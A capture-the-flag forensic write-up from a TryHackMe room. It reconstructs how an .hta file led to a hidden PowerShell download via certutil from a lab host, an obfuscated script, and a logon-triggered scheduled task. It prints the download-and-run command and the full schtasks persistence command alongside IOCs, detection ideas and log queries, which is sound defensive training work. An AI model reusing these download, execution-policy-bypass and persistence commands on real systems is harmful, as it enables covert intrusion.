# Investigation Report: Handbook for the Recently Compromised

| | |
|---|---|
| **Platform** | TryHackMe, Log Analysis / Windows Forensics |
| **Host** | THM-JCOLLINS |
| **User account** | THM-JCOLLINS\j.collins (LogonId `0x32D90`, session 1) |
| **Evidence** | Sysmon Operational log (`.evtx`), PowerShell Operational log (`.evtx`) |
| **Activity window** | 2026-10-02, 05:01 to 05:03 UTC |
| **Analyst** | Martha Waithaka |

---

## 1. Executive summary

A Windows workstation was flagged for unusual activity. Analysis of its Sysmon and PowerShell logs shows that, within a single logon session, `explorer.exe` (PID 4408) started two separate sequences of activity roughly one minute apart.

The first was an interactive PowerShell session that ran reconnaissance commands (`whoami`, `ipconfig`, `tasklist`). The second was an execution chain that began when `mshta.exe` ran `pipeline-check.hta` from the user's Downloads folder. That launched a hidden PowerShell, which used the built-in `certutil.exe` to download `pipeline-sync.ps1` from `pipeline-cdn.thm:8088` into the Temp folder and run it with `-ep bypass`. The script, whose contents were captured by script block logging, then called `schtasks.exe` to create a task named `StudioPipelineSync` that runs a hidden PowerShell script at every logon with the highest run level.

In short: the host went from a user-launched `.hta` file to a download, script execution and a persistence mechanism in under four seconds, using only built-in Windows tools.

---

## 2. Scope, evidence and tools

**Evidence provided:** Windows event logs exported as `.evtx` files.

**Tools used:**
- Windows Event Viewer, for reading and validating individual events
- PowerShell `Get-WinEvent`, for queries across the saved logs (see [Appendix A](#appendix-a-queries-used))

**Event types used:**

| Source | Event ID | Meaning |
|---|---|---|
| Sysmon | 1 | Process creation |
| Sysmon | 11 | File creation |
| Sysmon | 12 / 13 | Registry key/value changes |
| Sysmon | 22 | DNS query |
| PowerShell | 4104 | Script block logging |

---

## 3. Methodology

The aim was to build a timeline that could be defended event by event. These are the practices I followed:

1. **Linked processes by GUID, not PID.** Windows reuses PIDs, so every parent/child relationship in this report was confirmed by matching a child's `ParentProcessGuid` to the parent's `ProcessGuid`.
2. **Normalised time.** My machine displays local time (UTC+3), so `TimeCreated` is 3 hours ahead of the `UtcTime` field inside each message. All times in this report are UTC, taken from `UtcTime` unless stated otherwise.
3. **Validated my own queries.** When a query returned nothing, I re-ran it with a PID I knew existed. This showed the first problems were a wrong search target (the PID I was looking for was a `ProcessId`, not a `ParentProcessId`) rather than missing data.
4. **Kept observation and inference apart.** Each finding below states what the logs show, and where a conclusion goes beyond them, it is labelled as an assessment.
5. **Used a second log source.** The Sysmon process events were cross-checked against PowerShell script block logs, which gave the script's actual contents.

---

## 4. Timeline

All times UTC, 2026-10-02, user `THM-JCOLLINS\j.collins`, LogonId `0x32D90`.

| Time (UTC) | Parent → Process | Description | Source |
|---|---|---|---|
| 05:01:04.348 | explorer (4408) → powershell (1576) | Interactive PowerShell opened, no arguments | Sysmon 1 |
| 05:01:08.476 | powershell (1576) → whoami (3712) | User/identity check | Sysmon 1 |
| 05:01:11.872 | powershell (1576) → ipconfig (2160) | Network configuration check | Sysmon 1 |
| 05:01:14.202 | powershell (1576) → tasklist (6192) | Running process listing | Sysmon 1 |
| 05:01:22.858 | powershell (1576) → notepad (5204) | Notepad opened, no file argument | Sysmon 1 |
| 05:01:55.305 | powershell (1576) → explorer (7572) | Second explorer instance started | Sysmon 1 |
| 05:02:05.238 | explorer (4408) → mshta (6052) | `pipeline-check.hta` opened from Downloads | Sysmon 1 |
| 05:02:05.480 | mshta (6052) → powershell (2052) | Hidden PowerShell carrying the certutil download command | Sysmon 1 |
| 05:02:06.830 | powershell (2052) → certutil (5032) | `certutil -urlcache -f` download started | Sysmon 1 |
| 05:02:06.955 | certutil (5032) | Download cached in `INetCache\IE\...\pipeline-sync[1].ps1` | Sysmon 11 |
| 05:02:06.957 | certutil (5032) | `pipeline-sync.ps1` written to the user's Temp folder | Sysmon 11 |
| 05:02:06.974 | powershell (2052) → powershell (1776) | Downloaded script run with `-ep bypass` | Sysmon 1 |
| 05:02:07 | powershell (1776) | Script contents logged | PowerShell 4104 |
| 05:02:08.209 | powershell (1776) → schtasks (5800) | `StudioPipelineSync` task creation command run | Sysmon 1 |

### Process tree
<img width="1306" height="770" alt="image" src="https://github.com/user-attachments/assets/62aa9f56-ef87-482f-846c-37c3d739fdbd" />

*Figure 1: Both branches start from the same explorer.exe instance. Purple is the interactive PowerShell session; coral is the mshta execution chain.*

---

## 5. Findings

### Finding 1: A hands-on discovery session ran first

**What the logs show.** At 05:01:04, `explorer.exe` (4408) launched `powershell.exe` (1576) with no arguments. Over the next 18 seconds that session ran `whoami`, `ipconfig` and `tasklist`, each with no arguments and a few seconds apart, then opened `notepad.exe`. At 05:01:55 it also started a second `explorer.exe` (7572).

**Why it matters.** Identity, network and process listing are common first steps for someone orienting themselves on a host. The spacing between commands (2 to 4 seconds) is consistent with typed, interactive use. The parent GUID in all five children matches PowerShell 1576's own ProcessGuid, so the grouping is confirmed.


<img width="1092" height="528" alt="09" src="https://github.com/user-attachments/assets/51cf7889-a55e-4eca-aa73-677fef5cfc8a" />
![PowerShell 1576 session start](screenshots/07-powershell-session-start.png)

*Figure 2: PowerShell 1576 starting, with parent explorer.exe 4408 (ParentProcessGuid `{...6e75-6abe-5500...}`).*

![Children of PowerShell 1576](screenshots/08-powershell-1576-children.png)

*Figure 3: Every process launched by PowerShell 1576, newest first.*

---

### Finding 2: `mshta.exe` ran an HTML Application from Downloads

**What the logs show.** At 05:02:05, `explorer.exe` 4408, the same instance that opened the PowerShell session, started `mshta.exe` (6052) with `C:\Users\j.collins\Downloads\pipeline-check.hta` as its argument.

**Why it matters.** `mshta.exe` is the Windows host for `.hta` files, which can run script with the user's privileges. The working directory of every process in this chain is `Downloads`, tying the whole chain to that folder. This is the earliest event in the execution chain, and the parent GUID links it to the same explorer instance as Finding 1.

<img width="1089" height="543" alt="01" src="https://github.com/user-attachments/assets/ae2911e6-2432-4767-af38-ea33e1582e5f" />
![mshta process creation](screenshots/01-mshta-execution.png)

*Figure 4: mshta.exe (6052) launching `pipeline-check.hta`, parent explorer.exe 4408.*

---

### Finding 3: A hidden PowerShell used `certutil` to download a script

**What the logs show.** 0.24 seconds after `mshta.exe` started, it launched `powershell.exe` (2052) with `-nop -w hidden` (no profile, hidden window). The command line finds `certutil.exe` with a wildcard (`certu*.exe`) and runs `-urlcache -f http://pipeline-cdn.thm:8088/pipeline-sync.ps1` to save the file into the Temp folder, then runs it with `powershell -ep bypass`.

The follow-up events confirm that this ran as written:
- `certutil.exe` (5032) started with PowerShell 2052 as its parent (GUID-confirmed).
- certutil wrote `pipeline-sync[1].ps1` to the INetCache folder, then `pipeline-sync.ps1` to `AppData\Local\Temp`.
- PowerShell 1776 started 17 ms after the file landed and ran that file.

**Why it matters.** `certutil` is a legitimate certificate tool that can also fetch files from URLs. Resolving it by wildcard rather than by name, together with a hidden window and execution policy bypass, are all choices that reduce what is visible to the user and to simple string-based detections.

<img width="1084" height="576" alt="02" src="https://github.com/user-attachments/assets/cabab367-cb9a-4267-ac4b-9b2bd324d146" />
![PowerShell 2052 with certutil command](screenshots/02-powershell-certutil-command.png)

*Figure 5: Hidden PowerShell 2052 carrying the certutil download command, parent mshta.exe 6052.*

<img width="1090" height="569" alt="03" src="https://github.com/user-attachments/assets/66b31cac-8a17-41c7-98f3-13529e3ed51c" />
![certutil process creation](screenshots/03-certutil-process.png)

*Figure 6: certutil.exe (5032) running `-urlcache -f` against `pipeline-cdn.thm:8088`.*

![certutil writing the script to Temp](screenshots/04-certutil-file-write.png)

*Figure 7: Sysmon Event ID 11, certutil.exe creating `Temp\pipeline-sync.ps1`.*

---

### Finding 4: Script block logging exposed an obfuscated script

**What the logs show.** PowerShell Event ID 4104 recorded the contents of `C:\Users\j.collins\AppData\Local\Temp\pipeline-sync.ps1` (ScriptBlockId `2b2a68a0-ea6a-43f8-b971-4b2db58eeff6`) at 05:02:07, between PowerShell 1776 starting and `schtasks.exe` running. Most strings in it are built from joined fragments, such as `'S'+'tu'+'dioPi'+...`. Reassembled, the script does the following:

| Step | What it does |
|---|---|
| 1 | Sends one HTTP request to `http://pipeline-cdn.thm:8088/checkin`, ignoring the response and any error |
| 2 | Runs `schtasks /create` for a task named `StudioPipelineSync` that starts a hidden PowerShell script at `C:\Users\j.collins\AppData\Roaming\PipelineSync\pipeline-sync.ps1` at logon, with the highest run level |
| 3 | Decodes a Base64 string |
| 4 | Creates `%TEMP%\PipelineSync` and writes the decoded text to `.sync-cache` inside it |

**Why it matters.** Splitting strings in this way prevents simple searches for words like "schtasks" or "pipeline-cdn" from matching the raw script. Script block logging records the code after PowerShell has assembled it, which is why the content was readable here. I reassembled the fragments by hand and confirmed the `schtasks` line is identical to the command line in Finding 5.

The decoded Base64 value is a flag from the TryHackMe room and is not reproduced in this report.

![Script block log, Event ID 4104](screenshots/06-scriptblock-4104-redacted.png)

*Figure 8: Event ID 4104 showing the obfuscated script. The Base64 line is redacted.*

---

### Finding 5: A scheduled task was set up to run at every logon

**What the logs show.** At 05:02:08, PowerShell 1776 (the process running the Temp script) launched `schtasks.exe` (5800) with:

```
schtasks /create /tn StudioPipelineSync /tr "powershell -nop -w hidden -f C:\Users\j.collins\AppData\Roaming\PipelineSync\pipeline-sync.ps1" /sc onlogon /rl highest /f
```

| Option | Meaning |
|---|---|
| `/tn StudioPipelineSync` | Task name |
| `/tr "..."` | Command to run: hidden PowerShell, no profile, running a script from `AppData\Roaming` |
| `/sc onlogon` | Trigger at every user logon |
| `/rl highest` | Run with the highest privileges available to the account |
| `/f` | Overwrite if the task already exists |

**Why it matters.** A task that triggers at logon and runs a hidden script is a standard way to keep code running after a reboot. The task name resembles a legitimate studio pipeline tool. The parent GUID of `schtasks.exe` matches PowerShell 1776, and the command line is identical to the one in the script block log from Finding 4, which links the two sources.

![schtasks process creation](screenshots/05-schtasks-creation.png)

*Figure 9: schtasks.exe (5800) creating `StudioPipelineSync`, parent PowerShell 1776.*

---

### Finding 6: The whole chain is visible in one query

A single time-window query over the Sysmon log returns all five processes in the chain: mshta, PowerShell 2052, certutil, PowerShell 1776 and schtasks. It shows a full sequence from `.hta` launch to scheduled-task command in 2.97 seconds (05:02:05.238 to 05:02:08.209).

![Attack chain query](screenshots/09-attack-chain-query.png)

*Figure 10: Chain query output, read from bottom to top (oldest event last). `StartTime` and `EndTime` in the query are local time (UTC+3).*

---

### Finding 7: Edge activity in the logs was checked and ruled out

Several Microsoft Edge events appear in the same period: an auto-launch value under the user's `Run` key, two helper processes, and `.dll` files unpacked into Temp. I examined these because Sysmon tagged the Run-key changes for review.

- All Edge processes ran from the standard install path with the same file version (154.0.4258.48).
- The Run-key value Edge set points back to its own `msedge.exe`.
- The Temp folders hold the PID of the Edge process that wrote them (for example `msedge_chrome_Unpacker_BeginUnzipping5864_...`).
- None of these processes shares a parent, GUID or command line with the two chains above.

I assessed this as routine browser behaviour and kept it out of the attack timeline.

---

## 6. What the attacker achieved on the host

Based on the evidence:

1. **Code execution** under the `j.collins` account at Medium integrity, started by opening `pipeline-check.hta`.
2. **Reconnaissance** of identity, network configuration and running processes through an interactive PowerShell session.
3. **Remote content retrieval:** a script downloaded from `pipeline-cdn.thm:8088` and executed locally, using only built-in Windows tools.
4. **Evasion:** hidden windows, execution policy bypass, wildcard tool resolution and string-fragment obfuscation throughout.
5. **A persistence attempt:** a command to register `StudioPipelineSync`, designed to run at each logon with the highest run level.

---

## 7. Indicators of compromise

| Type | Value | Notes |
|---|---|---|
| File | `C:\Users\j.collins\Downloads\pipeline-check.hta` | Run by mshta.exe |
| File | `C:\Users\j.collins\AppData\Local\Temp\pipeline-sync.ps1` | Written by certutil.exe, then executed |
| File | `C:\Users\j.collins\AppData\Local\Microsoft\Windows\INetCache\IE\2YBVE1ZZ\pipeline-sync[1].ps1` | URL cache copy |
| File path | `C:\Users\j.collins\AppData\Roaming\PipelineSync\pipeline-sync.ps1` | Target of the scheduled task |
| File path | `%TEMP%\PipelineSync\.sync-cache` | Written by the script |
| Scheduled task | `StudioPipelineSync` | Logon trigger, highest run level |
| Hostname | `pipeline-cdn.thm` | Resolved to `127.0.0.1` in the logged DNS queries |
| URL | `http://pipeline-cdn.thm:8088/pipeline-sync.ps1` | Download source |
| URL | `http://pipeline-cdn.thm:8088/checkin` | Contacted by the script |
| Command line | `certutil -urlcache -f` | Used for download |
| Command line | `powershell -ep bypass`, `-w hidden`, `-nop` | Used throughout the chain |

---

## 8. Detection opportunities

Each of these behaviours appears in the logs and could be turned into an alert:

| Behaviour | Where it appears | Why it works |
|---|---|---|
| `mshta.exe` spawning `powershell.exe` | Sysmon 1: parent `mshta.exe`, child `powershell.exe` | `.hta` files rarely need to launch PowerShell in normal use |
| `certutil.exe` with `-urlcache` and `-f` plus a URL | Sysmon 1 command line | Certificate tool being used to download files |
| PowerShell with `-w hidden` and `-ep bypass` | Sysmon 1 command line | Combined hidden-window and policy-bypass flags |
| `schtasks.exe /create` with `/sc onlogon` from a script | Sysmon 1: parent is `powershell.exe` | Task creation by scripts, not by administrators |
| Many string concatenations in one script block | PowerShell 4104 | Pattern typical of obfuscation |
| Files written to Temp or Roaming that are then executed | Sysmon 11, then Sysmon 1 | Writable locations commonly used for staging |

---

## 9. Recommendations

- Block or restrict `mshta.exe` where it isn't needed (for example with application control rules).
- Alert on `certutil.exe` network downloads and consider blocking its outbound web access.
- Keep PowerShell script block logging and Sysmon enabled and forward them to a central log store. They are what made this reconstruction possible.
- Enforce PowerShell Constrained Language Mode or application allow-listing on user workstations.
- Review and remove the `StudioPipelineSync` task and any copies of `pipeline-sync.ps1` and `pipeline-check.hta`.
- Reset the credentials of `j.collins` and review activity for that account after 2026-10-02 05:01 UTC.

---

## 10. Scope notes

The room supplies exported logs only, so some questions sit outside the evidence:

- The contents of `pipeline-check.hta` and the way it reached the Downloads folder are not in the logs. The parent process (explorer.exe) is, which is why the chain begins at that point.
- The Sysmon configuration recorded the `schtasks.exe` command but not the task's registration result, so I describe the task as "created by command" in this report and have not verified it in the Task Scheduler log.
- The script's check-in request and the second copy of the script under `AppData\Roaming` are referenced in the script and task, but no matching event for them appears in the logs I was given.
- `CreationUtcTime` on the Temp copy of `pipeline-sync.ps1` (04:54:45) differs from the event time (05:02:06.957). The log doesn't say why.
- For the two DNS events for `pipeline-cdn.thm`, the `UtcTime` field differs from the log's `TimeCreated` by about two minutes. I ordered the timeline using process and file events, where both fields agree.
- Edge helper PID 6560 (parent of Edge 5864) has no creation event in the log. It doesn't affect the attack chain.

---

## 11. Skills demonstrated

- Reading and correlating Sysmon process, file, registry and DNS events
- Rebuilding a process tree from ProcessGuid and ParentProcessGuid
- Writing PowerShell queries against `.evtx` files and validating them against known data
- Analysing PowerShell script block logs and reversing string-fragment obfuscation
- Identifying living-off-the-land binaries (`mshta`, `certutil`, `schtasks`, `powershell`)
- Separating confirmed evidence from inference, and noting where data fields disagree
- Writing indicators, detection ideas and recommendations from the findings

---

## Appendix A: Queries used

Open a saved log in Event Viewer with *Action > Open Saved Log*. PowerShell queries below use the file path from my lab; replace it with yours.

**Find events mentioning a value (for example a PID or filename):**
```powershell
Get-WinEvent -Path 'Z:\Microsoft-Windows-Sysmon%4Operational.evtx' |
  Where-Object { $_.Message -match 'pipeline-check|certutil' } |
  Format-List TimeCreated, Id, Message
```

**Match a process by its own ProcessId, not its parent:**
```powershell
Get-WinEvent -Path 'Z:\Microsoft-Windows-Sysmon%4Operational.evtx' |
  Where-Object { $_.Message -match '(?m)^\s*ProcessId: 5864' } |
  Format-List TimeCreated, Id, Message
```

**Children of a given parent PID, as a table:**
```powershell
Get-WinEvent -Path 'Z:\Microsoft-Windows-Sysmon%4Operational.evtx' |
  Where-Object { $_.Id -eq 1 } |
  ForEach-Object {
    $d=@{}; ([xml]$_.ToXml()).Event.EventData.Data | ForEach-Object { $d[$_.Name]=$_.'#text' }
    if ($d.ParentProcessId -eq '1576') { [pscustomobject]@{Time=$d.UtcTime; PID=$d.ProcessId; Image=Split-Path $d.Image -Leaf; Parent=Split-Path $d.ParentImage -Leaf; ParentPID=$d.ParentProcessId} }
  } | Format-Table
```

**The attack chain in a time window (local time, UTC+3):**
```powershell
Get-WinEvent -FilterHashtable @{Path='Z:\Microsoft-Windows-Sysmon%4Operational.evtx'; Id=1; StartTime='10/2/2026 8:02:05 AM'; EndTime='10/2/2026 8:02:09 AM'} |
  ForEach-Object {
    $d=@{}; ([xml]$_.ToXml()).Event.EventData.Data | ForEach-Object { $d[$_.Name]=$_.'#text' }
    [pscustomobject]@{Time=$d.UtcTime; PID=$d.ProcessId; Image=Split-Path $d.Image -Leaf; ParentPID=$d.ParentProcessId; CommandLine=$d.CommandLine}
  } | Format-List
```

**Find a script block by its ID in the PowerShell log:**
```powershell
Get-WinEvent -Path '<path-to-powershell-log>.evtx' |
  Where-Object { $_.Message -match '2b2a68a0-ea6a-43f8-b971-4b2db58eeff6' } |
  Format-List TimeCreated, Id, Message
```
